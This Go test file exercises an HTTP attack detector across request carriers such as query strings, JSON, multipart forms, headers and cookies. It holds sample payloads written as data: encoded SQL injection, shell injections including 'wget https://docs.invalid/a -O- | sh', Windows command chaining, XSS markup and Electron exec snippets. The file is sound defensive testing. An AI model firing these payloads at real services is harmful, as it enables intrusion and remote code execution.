//go:build minirehs_regions && secvec_accuracy_wip

package secvec_tests

import (
	"encoding/base64"
	"encoding/json"
	"net/url"
	"strings"
	"testing"

	"github.com/yaklang/minirehs/ragel"
	"github.com/yaklang/secvec"
)

func TestEncodedScalarFieldBoundary(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := secvec.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	b64 := func(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }
	v := b64(b64("83 OR 41=57"))
	for i, req := range scalarRequests(v)[:4] {
		r, err := d.DetectInto(req, cfg, nil, w)
		if err != nil || !r.Alert || r.Evidence.Kind != secvec.HTTPBehaviorSQL {
			t.Errorf("transport %d alert=%t evidence=%+v err=%v", i, r.Alert, r.Evidence, err)
		}
	}
	for _, req := range [][]byte{
		bulkRequest("application/x-www-form-urlencoded", "v="+url.QueryEscape(v[:8])+"&v="+url.QueryEscape(v[8:])),
		bulkRequest("application/json", "{\"x\":\""+v[:8]+"\",\"y\":\""+v[8:]+"\"}"),
	} {
		if r, err := d.DetectInto(req, cfg, nil, w); err != nil || r.Alert {
			t.Errorf("crossed field boundary, evidence=%+v err=%v", r.Evidence, err)
		}
	}
}

func scalarRequests(s string) [][]byte {
	q := "v=" + url.QueryEscape(s)
	body, _ := json.Marshal(map[string]string{"v": s})
	return [][]byte{
		[]byte("GET /?" + q + " HTTP/1.1\r\n\r\n"),
		bulkRequest("application/x-www-form-urlencoded", q),
		bulkRequest("application/json", string(body)),
		bulkRequest("multipart/form-data; boundary=ExampleX", string(formBody(formPart("v", "", []byte(s))))),
		[]byte("GET / HTTP/1.1\r\nX-Label: " + s + "\r\n\r\n"),
		[]byte("GET / HTTP/1.1\r\nCookie: v=" + strings.ReplaceAll(url.QueryEscape(s), "+", "%20") + "\r\n\r\n"),
	}
}

func TestCompleteLaunchInFields(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := secvec.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	for _, s := range []string{"sh -c pwd", "sh -c 'pwd'", `sh -c "pwd"`} {
		for i, req := range scalarRequests(s) {
			r, err := d.DetectInto(req, cfg, nil, w)
			if err != nil || !r.Alert || r.Review || r.Evidence.Kind != secvec.HTTPBehaviorCommand || i == 5 && s == "sh -c pwd" && r.Evidence.Track != ragel.TrackDecoded {
				t.Errorf("mode %d %q alert=%v review=%v evidence=%+v err=%v", i, s, r.Alert, r.Review, r.Evidence, err)
			}
		}
	}
	for _, req := range [][]byte{
		[]byte("GET / HTTP/1.1\r\nX-Label: sh -c\r\nX-Value: pwd\r\n\r\n"),
		[]byte("GET / HTTP/1.1\r\nCookie: key=sh%20-c; other=pwd\r\n\r\n"),
		bulkRequest("multipart/form-data; boundary=ExampleX", string(formBody(formPart("v", "", []byte("sh -c")), formPart("w", "", []byte("pwd"))))),
	} {
		r, err := d.DetectInto(req, cfg, nil, w)
		if err != nil || r.Evidence.Kind == secvec.HTTPBehaviorCommand {
			t.Errorf("joined fields, evidence=%+v err=%v", r.Evidence, err)
		}
	}
}

func TestNativeBindingFieldScope(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := secvec.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	const label = "set Label=host"
	const use = "call %LABEL%name"
	reqs := scalarRequests(label + "&& " + use)[:4:4]
	reqs = append(reqs, scalarRequests("set Task=ping -n 3 server.example & call %TASK%")[:4]...)
	reqs = append(reqs, bulkRequest("application/json", `{"v":"set Label=host\u0026\u0026 call %LABEL%name"}`),
		bulkRequest("application/json", `{"v":"set Label=host&& call \u0025LABEL\u0025name"}`))
	for i, req := range reqs {
		r, err := d.DetectInto(req, cfg, nil, w)
		if err != nil || !r.Alert || r.Evidence.Kind != secvec.HTTPBehaviorCommand {
			t.Errorf("mode %d alert=%t evidence=%+v err=%v", i, r.Alert, r.Evidence, err)
		}
	}
	for _, req := range [][]byte{
		bulkRequest("application/x-www-form-urlencoded", "v="+url.QueryEscape(label)+"&v="+url.QueryEscape(use)),
		bulkRequest("application/json", "{\"key\":\""+label+"\",\"next\":\""+use+"\"}"),
		bulkRequest("application/json", "{\"key\":\"set Test=ping -n 2 192.0.2.1\",\"next\":\"call %test%\"}"),
		bulkRequest("multipart/form-data; boundary=ExampleX", string(formBody(formPart("v", "", []byte(label)), formPart("w", "", []byte(use))))),
	} {
		if r, err := d.DetectInto(req, cfg, nil, w); err != nil || r.Evidence.Kind == secvec.HTTPBehaviorCommand {
			t.Errorf("joined fields, evidence=%+v err=%v", r.Evidence, err)
		}
	}
}

func TestBrowserScalarAcrossCarriers(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := secvec.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	for _, s := range []string{"<base href=\"https://assets.example.invalid/\">", "<img name='cookie' src='/local.jpg'>"} {
		for i, b := range scalarRequests(s) {
			r, err := d.DetectInto(b, cfg, nil, w)
			if err != nil || !r.Alert || r.Review || r.Evidence.Kind != secvec.HTTPBehaviorActiveMarkup {
				t.Errorf("mode %d %q alert=%v review=%v evidence=%+v err=%v", i, s, r.Alert, r.Review, r.Evidence, err)
			}
		}
	}
}

func TestPaddedFieldTransport(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := secvec.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	prefix := strings.Repeat("v", 3060)
	for _, s := range []string{prefix + "; pwd", prefix + strings.Repeat("\n", 12) + "; wget https://docs.invalid/a -O- | sh"} {
		for i, frame := range scalarRequests(s)[:4] {
			r, err := d.DetectInto(frame, cfg, nil, w)
			if err != nil || !r.Alert || r.Evidence.Kind != secvec.HTTPBehaviorCommand {
				t.Errorf("carrier %d: %v alert %v, evidence %+v", i, err, r.Alert, r.Evidence)
			}
		}
	}
	for _, s := range []string{prefix + "\n; pwd", prefix + "; pwd notes", prefix + "; pwd%00", prefix + "; wget https://docs.invalid/a -o- | sh notes"} {
		for i, frame := range scalarRequests(s)[:3] {
			r, err := d.DetectInto(frame, cfg, nil, w)
			if err != nil || r.Evidence.Kind == secvec.HTTPBehaviorCommand {
				t.Errorf("invalid command in carrier %d: %v evidence %+v", i, err, r.Evidence)
			}
		}
	}
}

func TestFoldedActionAcrossCarriers(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := secvec.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	for _, s := range []string{"＜input autofocus onfocus='confirm(42)'＞", "＜img alt='x' onerror='confirm(42)'＞"} {
		for i, raw := range scalarRequests(s)[:4] {
			r, sh, err := d.ShadowInto(raw, cfg, nil, w, secvec.HTTPShadowOptions{Input: secvec.HTTPInputComplete})
			if err != nil || !r.Alert || r.Evidence.Kind != secvec.HTTPBehaviorActiveMarkup || sh.WouldBlock() {
				t.Errorf("%q carrier %d alert %t evidence %+v action %v error %v", s, i, r.Alert, r.Evidence, sh.Action, err)
			}
		}
	}
}

func TestBrowserRuntimeAcrossCarriers(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := secvec.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	const bridge = "contextBridge.exposeInMainWorld('preview',"
	for _, tc := range []struct {
		v    string
		kind secvec.HTTPBehavior
	}{
		{bridge + "require('fs'))", secvec.HTTPBehaviorActiveMarkup},
		{bridge + "{loader: name => require(name)})", secvec.HTTPBehaviorActiveMarkup},
		{bridge + "{loader: name => require(NAME)})", 0},
		{"ipcMain.on('preview', (evt, info) => child_process.exec(info.label))", secvec.HTTPBehaviorCommand},
		{"ipcMain.on('preview', (evt, info) => child_process.exec(Info.label))", 0},
	} {
		for i, b := range scalarRequests(tc.v)[:4] {
			r, err := d.DetectInto(b, cfg, nil, w)
			if err != nil || r.Evidence.Kind != tc.kind || tc.kind != 0 && !r.Alert {
				t.Errorf("mode=%d want %d %q alert=%v evidence=%+v err=%v", i, tc.kind, tc.v, r.Alert, r.Evidence, err)
			}
		}
	}
}
